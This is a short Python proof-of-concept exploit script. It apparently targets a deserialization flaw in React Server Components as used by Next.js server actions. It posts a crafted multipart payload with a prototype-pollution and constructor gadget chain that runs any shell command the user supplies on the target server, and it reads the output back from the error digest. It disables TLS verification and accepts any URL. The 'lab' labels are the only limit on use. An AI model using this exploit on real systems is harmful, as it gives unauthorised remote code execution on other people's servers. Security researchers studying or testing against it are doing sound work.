#!/usr/bin/env python3
# /// script
# dependencies = ["requests"]
# ///

import requests
import sys
import json
import urllib3
from urllib.parse import urlparse

# Silence HTTPS warnings for lab usage
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def normalize_url(url: str) -> str:
    parsed = urlparse(url)
    if not parsed.scheme:
        return "https://" + url
    return url.rstrip("/")

if len(sys.argv) < 2:
    print(f"Usage: {sys.argv[0]} <url> [command]")
    sys.exit(1)

BASE_URL = normalize_url(sys.argv[1])
CMD = sys.argv[2] if len(sys.argv) > 2 else "id"

print(f"[+] Target   : {BASE_URL}")
print(f"[+] Command  : {CMD}")

crafted_chunk = {
    "then": "$1:__proto__:then",
    "status": "resolved_model",
    "reason": -1,
    "value": '{"then":"$B0"}',
    "_response": {
        "_prefix": (
            "var out = process.mainModule.require('child_process')"
            f".execSync('{CMD}',{{timeout:5000}})"
            ".toString();"
            "throw Object.assign(new Error('NEXT_REDIRECT'),"
            "{digest: out});"
        ),
        "_formData": {
            "get": "$1:constructor:constructor"
        }
    }
}

files = {
    "0": (None, json.dumps(crafted_chunk)),
    "1": (None, '"$@0"'),
}

headers = {
    "Next-Action": "x",
    "User-Agent": "lab-poc"
}

try:
    r = requests.post(
        BASE_URL,
        files=files,
        headers=headers,
        timeout=10,
        verify=False  # OK for lab / self-signed TLS
    )
except requests.exceptions.RequestException as e:
    print(f"[!] Request failed: {e}")
    sys.exit(1)

print(f"[+] HTTP {r.status_code}")

# Command output is usually embedded in the response
print("========== RESPONSE ==========")
print(r.text)
print("================================")

# Try to extract command output if present
if "digest" in r.text:
    print("[+] Possible command output detected")
